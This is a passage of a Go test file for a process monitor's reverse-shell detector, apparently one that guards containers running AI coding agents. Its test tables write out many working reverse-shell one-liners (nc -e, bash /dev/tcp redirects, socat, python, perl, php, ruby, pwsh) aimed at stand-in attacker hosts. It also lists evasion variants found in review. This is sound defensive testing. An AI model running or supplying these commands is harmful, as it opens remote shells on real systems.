package monitor

import (
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/coipond/coi/internal/config"
)

func TestDetectReverseShells(t *testing.T) {
	tests := []struct {
		name      string
		processes []Process
		wantCount int
	}{
		{
			name: "detect nc -e reverse shell",
			processes: []Process{
				{PID: 1234, User: "root", Command: "nc -e /bin/bash 192.168.1.100 4444"},
				{PID: 1235, User: "root", Command: "bash"},
			},
			wantCount: 1,
		},
		{
			name: "detect bash tcp redirect",
			processes: []Process{
				{PID: 1234, User: "root", Command: "bash -i >& /dev/tcp/192.168.1.100/4444 0>&1"},
			},
			wantCount: 1,
		},
		{
			name: "normal processes",
			processes: []Process{
				{PID: 1234, User: "root", Command: "bash"},
				{PID: 1235, User: "root", Command: "ps aux"},
			},
			wantCount: 0,
		},

		// Issue #842: agent Bash tools wrap commands in a shell-snapshot line and
		// quote code that almost always contains ':' (PATH entries, dict/JSON
		// literals, URLs, log text). A bare-':' network heuristic turned every
		// agent-run interpreter one-liner into a kill-on-sight false positive.
		// These benign commands must NOT be flagged.
		{
			name: "benign python3 -c with PATH colon (issue #842)",
			processes: []Process{
				{PID: 1234, User: "1000", Command: `/bin/bash -c source /home/code/.claude/shell-snapshots/snapshot-bash-1.sh 2>/dev/null || true && export PATH=/usr/local/bin:/usr/bin:/bin && python3 -c "print(2+2)"`},
			},
			wantCount: 0,
		},
		{
			name: "benign python -c with dict literal colon (issue #842)",
			processes: []Process{
				{PID: 1234, User: "1000", Command: `python3 -c import json; print(json.dumps({"ok": True}))`},
			},
			wantCount: 0,
		},
		{
			name: "benign claude launcher echoing python -c in the prompt (issue #842)",
			processes: []Process{
				{PID: 1234, User: "1000", Command: `claude -p run python -c "print('hello: world')" to verify the fix`},
			},
			wantCount: 0,
		},
		{
			name: "benign perl/ruby/php one-liners without network indicators (issue #842)",
			processes: []Process{
				{PID: 1, User: "1000", Command: `perl -e print "time: ", scalar localtime, "\n"`},
				{PID: 2, User: "1000", Command: `ruby -e puts({a: 1, b: 2})`},
				{PID: 3, User: "1000", Command: `php -r echo date("H:i:s");`},
			},
			wantCount: 0,
		},

		// True positives must survive the tightened heuristic: real reverse
		// shells all carry a socket/tcp/udp keyword, an IP, or a
		// host:port endpoint.
		{
			name: "python reverse shell with socket+IP",
			processes: []Process{
				{PID: 1234, User: "1000", Command: `python3 -c import socket,subprocess,os;s=socket.socket();s.connect(("10.0.0.1",4444))`},
			},
			wantCount: 1,
		},
		{
			name: "php reverse shell via fsockopen to host:port",
			processes: []Process{
				{PID: 1234, User: "1000", Command: `php -r $s=fsockopen("evil.example.com",4444);exec("/bin/sh -i <&3 >&3 2>&3")`},
			},
			wantCount: 1,
		},
		{
			name: "socat tcp exec reverse shell",
			processes: []Process{
				{PID: 1234, User: "1000", Command: `socat TCP4:1.2.3.4:4444 EXEC:/bin/bash`},
			},
			wantCount: 1,
		},
		{
			// Regression: socat/EXEC: carry no sock/tcp/udp/IP/host:port token,
			// so the network gate would miss them — but they are unambiguous
			// tools and must fire regardless (code-review #842).
			name: "socat exec with no network token stays detected",
			processes: []Process{
				{PID: 1234, User: "1000", Command: `socat EXEC:bash`},
			},
			wantCount: 1,
		},
		// socat SYSTEM: is EXEC:'s twin; with a dotless host, decimal or IPv6
		// address there is no network indicator, so it must be self-sufficient
		// on a socat command line.
		// Benign agent commands that used to auto-kill the container (CRITICAL).
		{name: "rg for socat exec: in source", processes: []Process{{PID: 1, User: "1000", Command: `rg -n "exec:" internal/`}}, wantCount: 0},
		{name: "bash wrapper running rg exec:", processes: []Process{{PID: 1, User: "1000", Command: `/bin/bash -c source /tmp/snap.sh && rg -n "EXEC:" internal/monitor`}}, wantCount: 0},
		// The EXEC: gate asks the scope's word-by-word socat reading and the
		// whole-line check; interpreter code that merely carries exec: in a
		// string or a hash key passes neither and stays silent.
		{name: "python one-liner printing exec: text", processes: []Process{argvProcess("python3", "python3", "-c", "print('exec: done')")}, wantCount: 0},
		{name: "ruby one-liner with an exec: hash key", processes: []Process{argvProcess("ruby", "ruby", "-e", "puts({exec: 1})")}, wantCount: 0},
		{name: "grep for /dev/tcp/ in docs", processes: []Process{{PID: 1, User: "1000", Command: `grep -rn /dev/tcp/ docs`}}, wantCount: 0},
		{name: "loopback port probe via /dev/tcp", processes: []Process{{PID: 1, User: "1000", Command: `bash -c </dev/tcp/localhost/5432`}}, wantCount: 0},
		{name: "loopback /dev/tcp write probe", processes: []Process{{PID: 1, User: "1000", Command: `timeout 1 bash -c cat < /dev/null > /dev/tcp/127.0.0.1/8080`}}, wantCount: 0},
		{name: "perl -MIO::File", processes: []Process{{PID: 1, User: "1000", Command: `perl -MIO::File -e 'print 1'`}}, wantCount: 0},
		{name: "script named *.sh run with -i", processes: []Process{{PID: 1, User: "1000", Command: `./scripts/setup.sh -i`}}, wantCount: 0},
		{name: "hyphenated binary ending in -sh -i", processes: []Process{{PID: 1, User: "1000", Command: `/usr/local/bin/kube-sh -i`}}, wantCount: 0},
		{name: "python -c health-checking local dev server", processes: []Process{{PID: 1, User: "1000", Command: `python3 -c 'import urllib.request; print(urllib.request.urlopen("http://127.0.0.1:8000/health").status)'`}}, wantCount: 0},
		{name: "python -c touching docker.sock path", processes: []Process{{PID: 1, User: "1000", Command: `python3 -c 'import os; print(os.path.exists("/var/run/docker.sock"))'`}}, wantCount: 0},
		{name: "python -c reading SSH_AUTH_SOCK", processes: []Process{{PID: 1, User: "1000", Command: `python3 -c 'import os; print(os.environ.get("SSH_AUTH_SOCK"))'`}}, wantCount: 0},
		{name: "python -c printing a file:line", processes: []Process{{PID: 1, User: "1000", Command: `python3 -c 'print("error at app.py:12")'`}}, wantCount: 0},

		// ...while the real forms of those patterns still fire.
		// Bypasses found in review of the redirect-position rule: bash connects
		// through quotes, variables, >| and escapes; a 127.* prefix is not loopback.
		// Bypasses of the endpoint-regex version (#857 review): bash connects
		// with any of these, so only bare mentions and literal loopback
		// endpoints may be ignored.
		{name: "host from command substitution", processes: []Process{{PID: 1, User: "1000", Command: `bash -c exec 3<>/dev/tcp/$(echo 1.2.3.4)/4444; sh <&3 >&3`}}, wantCount: 1},
		{name: "quoted host", processes: []Process{{PID: 1, User: "1000", Command: `bash -c exec 3<>/dev/tcp/"1.2.3.4"/4444`}}, wantCount: 1},
		{name: "quoted port", processes: []Process{{PID: 1, User: "1000", Command: `bash -c exec 3<>/dev/tcp/1.2.3.4/"4444"`}}, wantCount: 1},
		{name: "port from backticks", processes: []Process{{PID: 1, User: "1000", Command: "bash -c exec 3<>/dev/tcp/1.2.3.4/`echo 4444`"}}, wantCount: 1},
		{name: "empty-quote concatenation", processes: []Process{{PID: 1, User: "1000", Command: `bash -c exec 3<>/dev/tcp/1.2.3.4''/4444`}}, wantCount: 1},
		{name: "service-name port", processes: []Process{{PID: 1, User: "1000", Command: `bash -c exec 3<>/dev/tcp/evil.com/https`}}, wantCount: 1},
		// A literal loopback host with a variable port is a local probe: the
		// port can't change the host (review of #859).
		{name: "loopback host with variable port", processes: []Process{{PID: 1, User: "1000", Command: `bash -c exec 3<>/dev/tcp/localhost/$P`}}, wantCount: 0},
		{name: "wait-for-port loop with $PORT", processes: []Process{{PID: 1, User: "1000", Command: `bash -c until echo > /dev/tcp/localhost/$PORT; do sleep 1; done`}}, wantCount: 0},
		{name: "wait-for-port with default expansion", processes: []Process{{PID: 1, User: "1000", Command: `bash -c until (</dev/tcp/127.0.0.1/${PORT:-8080}) 2>/dev/null; do sleep 1; done`}}, wantCount: 0},
		{name: "variable host is still checked", processes: []Process{{PID: 1, User: "1000", Command: `bash -c exec 3<>/dev/tcp/$H/$P`}}, wantCount: 1},
		{name: "loopback shorthand 127.1 probe", processes: []Process{{PID: 1, User: "1000", Command: `bash -c </dev/tcp/127.1/8080`}}, wantCount: 0},
		{name: "quoted loopback probe", processes: []Process{{PID: 1, User: "1000", Command: `bash -c </dev/tcp/"localhost"/5432`}}, wantCount: 0},
		{name: "grep for /dev/tcp/ in single quotes", processes: []Process{{PID: 1, User: "1000", Command: `grep -rn '/dev/tcp/' docs`}}, wantCount: 0},
		// socat net-address rule must not fire on look-alike words.
		{name: "k8s manifest with exec and tcpSocket probes", processes: []Process{{PID: 1, User: "1000", Command: "bash -c cat > k8s.yaml <<EOF livenessProbe:\n  exec:\n    command: [x]\n readinessProbe:\n  tcpSocket:\n    port: 8080\nEOF"}}, wantCount: 0},
		{name: "rg for tcp: or exec:", processes: []Process{{PID: 1, User: "1000", Command: `rg -n "tcp:|exec:" src/`}}, wantCount: 0},
		{name: "renamed socat with IPv6 address", processes: []Process{{PID: 1, User: "1000", Command: `/tmp/x tcp6:[2001:db8::1]:443 exec:sh`}}, wantCount: 1},
		{name: "renamed socat listener", processes: []Process{{PID: 1, User: "1000", Command: `/tmp/x tcp-listen:4444,reuseaddr exec:sh`}}, wantCount: 1},
		// False positives found in review of #858 (CRITICAL kills the agent's
		// container): wait-for-service loops probing loopback inside a subshell
		// or command substitution, and /dev/tcp text in non-shell programs.
		{name: "wait loop with subshell loopback probe", processes: []Process{{PID: 1, User: "1000", Command: `bash -c until (echo > /dev/tcp/localhost/5432) >/dev/null 2>&1; do sleep 1; done`}}, wantCount: 0},
		{name: "while-not subshell loopback probe", processes: []Process{{PID: 1, User: "1000", Command: `bash -c while ! (: </dev/tcp/127.0.0.1/6379); do sleep 1; done`}}, wantCount: 0},
		{name: "command substitution loopback read", processes: []Process{{PID: 1, User: "1000", Command: `bash -c x=$(</dev/tcp/localhost/80)`}}, wantCount: 0},
		{name: "nested bash -c with escaped quotes", processes: []Process{{PID: 1, User: "1000", Command: `bash -c bash -c "until (echo > \"/dev/tcp/localhost/5432\"); do sleep 1; done"`}}, wantCount: 0},
		{name: "git commit message mentioning /dev/tcp", processes: []Process{{PID: 1, User: "1000", Command: `git commit -m fix: detect /dev/tcp/host/port redirects`}}, wantCount: 0},
		{name: "grep for a loopback /dev/tcp path", processes: []Process{{PID: 1, User: "1000", Command: `grep -rn "/dev/tcp/127.0.0.1/" .`}}, wantCount: 0},
		{name: "sed rewriting /dev/tcp text", processes: []Process{{PID: 1, User: "1000", Command: `sed -i s|/dev/tcp/$host/$port|x| script.sh`}}, wantCount: 0},
		{name: "k8s manifest with exec and a tcp:// URL", processes: []Process{{PID: 1, User: "1000", Command: "bash -c cat > k.yaml <<EOF\n  exec:\n    command: [x]\n  value: \"tcp://docker:2375\"\nEOF"}}, wantCount: 0},
		{name: "double-quoted /dev/tcp path", processes: []Process{{PID: 1, User: "1000", Command: `bash -c exec 3<>"/dev/tcp/10.0.0.1/4444"; cat <&3 | sh >&3 2>&3`}}, wantCount: 1},
		{name: "single-quoted /dev/tcp path", processes: []Process{{PID: 1, User: "1000", Command: `bash -c exec 3<>'/dev/tcp/10.0.0.1/4444'; sh <&3 >&3`}}, wantCount: 1},
		{name: "/dev/tcp path in a variable", processes: []Process{{PID: 1, User: "1000", Command: `bash -c d=/dev/tcp/10.0.0.1/4444; exec 3<>$d; sh <&3 >&3 2>&3`}}, wantCount: 1},
		{name: "clobber redirect >| /dev/tcp", processes: []Process{{PID: 1, User: "1000", Command: `bash -c exec 3>|/dev/tcp/10.0.0.1/4444`}}, wantCount: 1},
		{name: "escaped /dev/tcp path", processes: []Process{{PID: 1, User: "1000", Command: `bash -c exec 3<>\/dev/tcp/10.0.0.1/4444`}}, wantCount: 1},
		{name: "/dev/tcp with variable port", processes: []Process{{PID: 1, User: "1000", Command: `bash -c exec 3<>/dev/tcp/evil.example.com/$PORT`}}, wantCount: 1},
		{name: "127.* DNS name is not loopback", processes: []Process{{PID: 1, User: "1000", Command: `bash -c exec 3<>/dev/tcp/127.0.0.1.evil.com/4444; sh <&3 >&3 2>&3`}}, wantCount: 1},
		{name: "localhost.* DNS name is not loopback", processes: []Process{{PID: 1, User: "1000", Command: `bash -c exec 3<>/dev/tcp/localhost.evil.com/4444`}}, wantCount: 1},
		{name: "python -c to 127.* DNS name:port", processes: []Process{{PID: 1, User: "1000", Command: `python3 -c 'import urllib.request; urllib.request.urlopen("http://127.0.0.1.evil.com:8000/x")'`}}, wantCount: 1},
		{name: "renamed socat binary with exec:", processes: []Process{{PID: 1, User: "1000", Command: `/tmp/x tcp:10.0.0.1:4444 exec:sh`}}, wantCount: 1},
		{name: "renamed socat with openssl and system:", processes: []Process{{PID: 1, User: "1000", Command: `/tmp/x openssl-connect:evil:443 system:sh`}}, wantCount: 1},
		{name: "IPv6 loopback /dev/tcp probe", processes: []Process{{PID: 1, User: "1000", Command: `bash -c </dev/tcp/::1/5432`}}, wantCount: 0},
		{name: "rg for /dev/tcp/ in quotes", processes: []Process{{PID: 1, User: "1000", Command: `rg -n "/dev/tcp/" internal/`}}, wantCount: 0},
		{name: "grep for exec: with a tcp word nearby", processes: []Process{{PID: 1, User: "1000", Command: `grep -rn "exec:" docs/tcp-notes.md`}}, wantCount: 0},
		{name: "bash exec fd to remote /dev/tcp", processes: []Process{{PID: 1, User: "1000", Command: `bash -c exec 5<>/dev/tcp/evil.example.com/443; cat <&5 | sh >&5`}}, wantCount: 1},
		{name: "udp redirect reverse shell", processes: []Process{{PID: 1, User: "1000", Command: `zsh -c 'zmodload x; cat >& /dev/udp/10.0.0.1/53 0>&1'`}}, wantCount: 1},
		{name: "perl -MIO reverse shell", processes: []Process{{PID: 1, User: "1000", Command: `perl -MIO -e '$c=new IO::Socket::INET(PeerAddr,"10.0.0.1:4444");STDIN->fdopen($c,r);'`}}, wantCount: 1},
		{name: "perl -MIO::Socket::INET", processes: []Process{{PID: 1, User: "1000", Command: `perl -MIO::Socket::INET -e 'print 1'`}}, wantCount: 1},
		{name: "perl -MIO reads code from stdin", processes: []Process{{PID: 1, User: "1000", Command: `perl -MIO`, Name: "perl"}}, wantCount: 1},
		{name: "perl -MIO::Socket::INET script", processes: []Process{{PID: 1, User: "1000", Command: `perl -MIO::Socket::INET rs.pl`, Name: "perl"}}, wantCount: 1},
		{name: "perl -mIO::Socket::INET script", processes: []Process{{PID: 1, User: "1000", Command: `perl -mIO::Socket::INET rs.pl`, Name: "perl"}}, wantCount: 1},
		{name: "python -c to remote host:port stays a one-liner match", processes: []Process{{PID: 1, User: "1000", Command: `python3 -c 'import urllib.request; urllib.request.urlopen("http://evil.example.com:8080/x")'`}}, wantCount: 1},
		{name: "socat EXEC: still fires", processes: []Process{{PID: 1, User: "1000", Command: `/usr/bin/socat tcp-connect:attacker:443 exec:/bin/sh,pty`}}, wantCount: 1},
		{name: "path-qualified sh -i still fires", processes: []Process{{PID: 1, User: "1000", Command: `/bin/sh -i`}}, wantCount: 1},

		{
			name:      "socat SYSTEM: with dotless hostname",
			processes: []Process{{PID: 1234, User: "1000", Command: `socat OPENSSL:attacker:443 SYSTEM:sh`}},
			wantCount: 1,
		},
		{
			name:      "socat SYSTEM: with decimal IP",
			processes: []Process{{PID: 1234, User: "1000", Command: `socat OPENSSL:3232235777:443 SYSTEM:/bin/sh`}},
			wantCount: 1,
		},
		{
			name:      "socat SYSTEM: with IPv6 address",
			processes: []Process{{PID: 1234, User: "1000", Command: `/usr/bin/socat OPENSSL:[2001:db8::1]:443 SYSTEM:sh`}},
			wantCount: 1,
		},
		{
			name:      "system: without socat is not a reverse shell",
			processes: []Process{{PID: 1234, User: "1000", Command: `kubectl get pods -n kube-system: --watch`}},
			wantCount: 0,
		},
		// Token anchoring stopped "sh -i" from matching inside these shell
		// names, so each must be listed explicitly.
		{name: "csh -i", processes: []Process{{PID: 1, User: "1000", Command: `csh -i`}}, wantCount: 1},
		{name: "tcsh -i", processes: []Process{{PID: 1, User: "1000", Command: `tcsh -i >& /dev/null`}}, wantCount: 1},
		{name: "mksh -i", processes: []Process{{PID: 1, User: "1000", Command: `/bin/mksh -i`}}, wantCount: 1},
		{name: "oksh -i", processes: []Process{{PID: 1, User: "1000", Command: `oksh -i`}}, wantCount: 1},
		{name: "lksh -i", processes: []Process{{PID: 1, User: "1000", Command: `lksh -i`}}, wantCount: 1},
		{name: "posh -i", processes: []Process{{PID: 1, User: "1000", Command: `posh -i`}}, wantCount: 1},
		{name: "yash -i", processes: []Process{{PID: 1, User: "1000", Command: `yash -i`}}, wantCount: 1},
		{name: "rbash -i", processes: []Process{{PID: 1, User: "1000", Command: `rbash -i`}}, wantCount: 1},
		{
			name: "nc -e with hostname (no dotted IP) stays detected",
			processes: []Process{
				{PID: 1234, User: "1000", Command: `nc -e /bin/bash evilhost 4444`},
			},
			wantCount: 1,
		},
		{
			name: "interactive bash shell flagged regardless of network indicator",
			processes: []Process{
				{PID: 1234, User: "1000", Command: `bash -i`},
			},
			wantCount: 1,
		},
		// Benign agent commands that only mention a tool name or contain a
		// pattern glued inside another word. Each was a CRITICAL match, which
		// auto-kills the container under the default auto_kill_on_critical.
		{
			name: "installing or locating socat is not a reverse shell",
			processes: []Process{
				{PID: 1, User: "1000", Command: `sudo apt-get install -y socat`},
				{PID: 2, User: "1000", Command: `which socat`},
			},
			wantCount: 0,
		},
		{
			name: "searching for powershell is not a reverse shell",
			processes: []Process{
				{PID: 1, User: "1000", Command: `rg -i powershell docs/`},
			},
			wantCount: 0,
		},
		{
			name: "rsync -e does not match nc -e",
			processes: []Process{
				{PID: 1, User: "1000", Command: `rsync -e ssh ./a ./b`},
			},
			wantCount: 0,
		},
		{
			name: "ssh -i does not match sh -i",
			processes: []Process{
				{PID: 1, User: "1000", Command: `ssh -i /home/code/.ssh/deploy_key git@github.com`},
			},
			wantCount: 0,
		},
		// The real attack forms of those patterns stay detected.
		{
			name: "netcat and sh by absolute path stay detected",
			processes: []Process{
				{PID: 1, User: "1000", Command: `/usr/bin/nc -e /bin/sh evilhost 4444`},
				{PID: 2, User: "1000", Command: `/bin/sh -i`},
			},
			wantCount: 2,
		},
		{
			name: "other interactive shells keep matching after token anchoring",
			processes: []Process{
				{PID: 1, User: "1000", Command: `zsh -i`},
				{PID: 2, User: "1000", Command: `/bin/dash -i`},
				{PID: 3, User: "1000", Command: `ksh -i`},
				{PID: 4, User: "1000", Command: `/bin/ash -i`},
				{PID: 5, User: "1000", Command: `fish -i`},
			},
			wantCount: 5,
		},
		// Strong patterns in another program's arguments are text: a search
		// pattern, a commit message, an agent prompt, a script's arguments or
		// an interpreter option's value.
		{name: "grep for bash -i", processes: []Process{{PID: 1, User: "1000", Command: `grep -rn bash -i .`}}, wantCount: 0},
		{name: "rg for socket.socket", processes: []Process{{PID: 1, User: "1000", Command: `rg -n socket.socket src/`}}, wantCount: 0},
		{name: "grep for fsockopen and System.Net.Sockets", processes: []Process{{PID: 1, User: "1000", Command: `grep -rnE fsockopen|System.Net.Sockets docs/`}}, wantCount: 0},
		{name: "commit message with reverse-shell commands", processes: []Process{{PID: 1, User: "1000", Command: `git commit -m detect bash -i, nc -e /bin/sh 10.0.0.1 4444 and socat tcp:10.0.0.1:4444 exec:sh`, Name: "git"}}, wantCount: 0},
		{name: "agent prompt with reverse-shell commands", processes: []Process{{PID: 1, User: "1000", Command: `claude -p explain why perl -MIO -e and ruby -rsocket count as bash -i over tcp`, Name: "claude"}}, wantCount: 0},
		{name: "agent shell wrapper running grep for bash -i", processes: []Process{{PID: 1, User: "1000", Command: `/bin/bash -c -l source /tmp/snap.sh && eval 'grep -rn "bash -i" .' < /dev/null && pwd -P >| /tmp/cwd`, Name: "bash"}}, wantCount: 0},
		{name: "shell wrapper committing a message with nc -e", processes: []Process{{PID: 1, User: "1000", Command: `bash -lc git commit -m "flag nc -e and socket.socket"`, Name: "bash"}}, wantCount: 0},
		{name: "python script given a pattern argument", processes: []Process{{PID: 1, User: "1000", Command: `python3 tools/scan.py --pattern socket.socket`, Name: "python3"}}, wantCount: 0},
		{name: "python script given a -c argument", processes: []Process{{PID: 1, User: "1000", Command: `python3 scan.py -c socket.socket`, Name: "python3"}}, wantCount: 0},
		{name: "perl script given a -e argument", processes: []Process{{PID: 1, User: "1000", Command: `perl x.pl -e fsockopen`, Name: "perl"}}, wantCount: 0},
		{name: "python module given a -c argument", processes: []Process{{PID: 1, User: "1000", Command: `python3 -m pytest -c socket.socket`, Name: "python3"}}, wantCount: 0},
		{name: "python -m with a glued module name", processes: []Process{{PID: 1, User: "1000", Command: `python3 -mcProfile tool.py socket.socket`, Name: "python3"}}, wantCount: 0},
		{name: "python -W with a glued value", processes: []Process{{PID: 1, User: "1000", Command: `python3 -Wignore::DeprecationWarning tool.py socket.socket`, Name: "python3"}}, wantCount: 0},
		{name: "busybox grep -c with a pattern", processes: []Process{{PID: 1, User: "1000", Command: `grep -c bash -i notes.txt`, Name: "busybox"}}, wantCount: 0},
		{name: "php -f with a glued script path", processes: []Process{{PID: 1, User: "1000", Command: `php -fRun.php fsockopen`, Name: "php"}}, wantCount: 0},
		{name: "php -F with a glued file", processes: []Process{{PID: 1, User: "1000", Command: `php -FRun.php fsockopen`, Name: "php"}}, wantCount: 0},
		{name: "php -S with a glued address", processes: []Process{{PID: 1, User: "1000", Command: `php -SEdge.local:8080 router.php fsockopen`, Name: "php"}}, wantCount: 0},
		{name: "php -t with a glued docroot", processes: []Process{{PID: 1, User: "1000", Command: `php -S 0:8080 -tRelease router.php fsockopen`, Name: "php"}}, wantCount: 0},
		{name: "php -c with a glued ini path", processes: []Process{{PID: 1, User: "1000", Command: `php -cRelease.ini tool.php fsockopen`, Name: "php"}}, wantCount: 0},
		{name: "php -d with a glued setting", processes: []Process{{PID: 1, User: "1000", Command: `php -dError_reporting=0 tool.php fsockopen`, Name: "php"}}, wantCount: 0},
		{name: "php -z with a glued extension", processes: []Process{{PID: 1, User: "1000", Command: `php -zBuild.so tool.php fsockopen`, Name: "php"}}, wantCount: 0},
		{name: "ruby -I with a glued path", processes: []Process{{PID: 1, User: "1000", Command: `ruby -Ilibexec tool.rb fsockopen`, Name: "ruby"}}, wantCount: 0},
		{name: "ruby -C with a glued directory", processes: []Process{{PID: 1, User: "1000", Command: `ruby -Cweb tool.rb fsockopen`, Name: "ruby"}}, wantCount: 0},
		{name: "ruby -E with a glued encoding", processes: []Process{{PID: 1, User: "1000", Command: `ruby -Eeuc-jp tool.rb bash -i`, Name: "ruby"}}, wantCount: 0},
		{name: "ruby -E with a spaced encoding", processes: []Process{{PID: 1, User: "1000", Command: `ruby -E UTF-8 script.rb fsockopen`, Name: "ruby"}}, wantCount: 0},
		{name: "ruby -E with a glued encoding pair", processes: []Process{{PID: 1, User: "1000", Command: `ruby -EUTF-8:UTF-8 script.rb fsockopen`, Name: "ruby"}}, wantCount: 0},
		{name: "ruby -r with a glued library", processes: []Process{{PID: 1, User: "1000", Command: `ruby -rset tool.rb fsockopen`, Name: "ruby"}}, wantCount: 0},
		{name: "php -f script given a -r argument", processes: []Process{{PID: 1, User: "1000", Command: `php -f tool.php -- -r fsockopen`, Name: "php"}}, wantCount: 0},
		{name: "python script after a long option with a value", processes: []Process{{PID: 1, User: "1000", Command: `python3 --check-hash-based-pycs never tool.py socket.socket`, Name: "python3"}}, wantCount: 0},
		{name: "heredoc body in a shell payload", processes: []Process{{PID: 1, User: "1000", Command: "bash -c cat > notes.md <<EOF\nbash -i is flagged\nnc -e /bin/sh x 1\nEOF", Name: "bash"}}, wantCount: 0},
		{name: "quoted heredoc body in a shell payload", processes: []Process{{PID: 1, User: "1000", Command: "bash -c cat <<'EOF' > notes.md\nbash -i; nc -e /bin/sh x 1\nEOF\necho done", Name: "bash"}}, wantCount: 0},
		{name: "tab-stripped heredoc body in a shell payload", processes: []Process{{PID: 1, User: "1000", Command: "sh -c if true; then\n\tcat <<-END\n\tbash -i\n\tEND\nfi", Name: "sh"}}, wantCount: 0},
		{name: "heredoc with a comment on its operator line", processes: []Process{{PID: 1, User: "1000", Command: "bash -c cat > f <<'EOF' # write config\nbash -i\nEOF", Name: "bash"}}, wantCount: 0},
		{name: "heredoc body in an eval'd payload", processes: []Process{{PID: 1, User: "1000", Command: "bash -c eval 'tee x.md <<\"EOF\"\nsocat tcp:10.0.0.1:4444 exec:sh\nEOF'", Name: "bash"}}, wantCount: 0},
		// Real forms fire, also inside a shell payload, through busybox, after
		// interpreter options or with an argv[0] that doesn't name the program.
		{name: "interactive bash in a shell payload", processes: []Process{{PID: 1, User: "1000", Command: `bash -c nohup bash -i >& /dev/null &`, Name: "bash"}}, wantCount: 1},
		{name: "nc -e in a shell payload", processes: []Process{{PID: 1, User: "1000", Command: `sh -c exec nc -e /bin/sh evilhost 4444`, Name: "sh"}}, wantCount: 1},
		{name: "python reverse shell in an eval'd payload", processes: []Process{{PID: 1, User: "1000", Command: `bash -c eval 'python3 -c "import pty,socket;s=socket.socket()"'`, Name: "bash"}}, wantCount: 1},
		{name: "env-wrapped socat in a shell payload", processes: []Process{{PID: 1, User: "1000", Command: `sh -c X=1 env -i socat OPENSSL:attacker:443 SYSTEM:sh`, Name: "sh"}}, wantCount: 1},
		{name: "python -c after an option with a value", processes: []Process{{PID: 1, User: "1000", Command: `python3 -W ignore -c import socket;s=socket.socket()`, Name: "python3"}}, wantCount: 1},
		{name: "upper-case program path", processes: []Process{{PID: 1, User: "1000", Command: `/BIN/BASH -i`, Name: "BASH"}}, wantCount: 1},
		{name: "interactive shell with a spoofed argv[0]", processes: []Process{{PID: 1, User: "1000", Command: `worker -i`, Name: "bash"}}, wantCount: 1},
		{name: "python with a spoofed argv[0]", processes: []Process{{PID: 1, User: "1000", Command: `worker -c import socket;s=socket.socket()`, Name: "python3"}}, wantCount: 1},
		{name: "nc -e in a bash -lc payload", processes: []Process{{PID: 1, User: "1000", Command: `bash -lc nc -e /bin/sh evilhost 4444`, Name: "bash"}}, wantCount: 1},
		{name: "nc -e after a shell -o option", processes: []Process{{PID: 1, User: "1000", Command: `bash -o pipefail -c nc -e /bin/sh evilhost 4444`, Name: "bash"}}, wantCount: 1},
		{name: "python with a spoofed argv[0] after -X", processes: []Process{{PID: 1, User: "1000", Command: `worker -X dev -c import pty;s=socket.socket()`, Name: "python3"}}, wantCount: 1},
		{name: "versioned python reverse shell", processes: []Process{{PID: 1, User: "1000", Command: `python3.12 -c import pty;s=socket.socket()`, Name: "python3.12"}}, wantCount: 1},
		{name: "versioned php reverse shell", processes: []Process{{PID: 1, User: "1000", Command: `php8.3 -r $s=fsockopen("evilhost",4444);`, Name: "php8.3"}}, wantCount: 1},
		{name: "python -c after -X with a value", processes: []Process{{PID: 1, User: "1000", Command: `python3 -X dev -c import socket;s=socket.socket()`, Name: "python3"}}, wantCount: 1},
		{name: "perl -e after -I with a value", processes: []Process{{PID: 1, User: "1000", Command: `perl -I lib -e use IO::Socket; fsockopen`, Name: "perl"}}, wantCount: 1},
		{name: "perl -le cluster", processes: []Process{{PID: 1, User: "1000", Command: `perl -le fsockopen`, Name: "perl"}}, wantCount: 1},
		{name: "perl -E one-liner with a network word", processes: []Process{{PID: 1, User: "1000", Command: `perl -E 'use IO::Socket; say 1'`, Name: "perl"}}, wantCount: 1},
		{name: "ruby -e one-liner with a network word", processes: []Process{{PID: 1, User: "1000", Command: `ruby -e 'require "socket"; TCPSocket.new("evilhost",4444)'`, Name: "ruby"}}, wantCount: 1},
		{name: "busybox nc -e", processes: []Process{{PID: 1, User: "1000", Command: `busybox nc -e /bin/sh evilhost 4444`, Name: "busybox"}}, wantCount: 1},
		{name: "busybox sh -i", processes: []Process{{PID: 1, User: "1000", Command: `busybox sh -i`, Name: "busybox"}}, wantCount: 1},
		{name: "busybox applet named by argv[0]", processes: []Process{{PID: 1, User: "1000", Command: `nc -e /bin/sh evilhost 4444`, Name: "busybox"}}, wantCount: 1},
		{name: "busybox shell named by argv[0] running nc -e", processes: []Process{{PID: 1, User: "1000", Command: `sh -c nc -e /bin/sh 10.0.0.1 4444`, Name: "busybox"}}, wantCount: 1},
		{name: "php -B begin code", processes: []Process{{PID: 1, User: "1000", Command: `php -B $s=fsockopen("evilhost",4444);exec("/bin/sh -i <&3 >&3"); -R 1;`, Name: "php"}}, wantCount: 1},
		{name: "php -E end code", processes: []Process{{PID: 1, User: "1000", Command: `php -E $s=fsockopen("evilhost",4444);`, Name: "php"}}, wantCount: 1},
		{name: "python -c after a long option with a value", processes: []Process{{PID: 1, User: "1000", Command: `python3 --check-hash-based-pycs never -c import pty;s=socket.socket()`, Name: "python3"}}, wantCount: 1},
		{name: "pwsh with a spoofed argv[0]", processes: []Process{{PID: 1, User: "1000", Command: `worker -c $c=New-Object System.Net.Sockets.TCPClient('10.0.0.1',4444)`, Name: "pwsh"}}, wantCount: 1},
		{name: "interactive bash after a heredoc", processes: []Process{{PID: 1, User: "1000", Command: "bash -c cat > notes.md <<EOF\ntext\nEOF\nbash -i", Name: "bash"}}, wantCount: 1},
		{name: "nc -e before a heredoc", processes: []Process{{PID: 1, User: "1000", Command: "sh -c nc -e /bin/sh evilhost 4444; cat <<EOF\ntext\nEOF", Name: "sh"}}, wantCount: 1},
		{name: "nc -e after a tab-stripped heredoc", processes: []Process{{PID: 1, User: "1000", Command: "sh -c cat <<-EOF\n\ttext\n\tEOF\nnc -e /bin/sh evilhost 4444", Name: "sh"}}, wantCount: 1},
		{name: "nc -e after a quoted heredoc delimiter line", processes: []Process{{PID: 1, User: "1000", Command: "sh -c cat <<'EOF'\nEOF'\nEOF\nnc -e /bin/sh evilhost 4444", Name: "sh"}}, wantCount: 1},
		{name: "nc -e after a shift in arithmetic", processes: []Process{{PID: 1, User: "1000", Command: "sh -c x=$((1<<2))\nnc -e /bin/sh evilhost 4444", Name: "sh"}}, wantCount: 1},
		{name: "nc -e after a here-string", processes: []Process{{PID: 1, User: "1000", Command: "bash -c cat <<<EOF\nnc -e /bin/sh evilhost 4444", Name: "bash"}}, wantCount: 1},
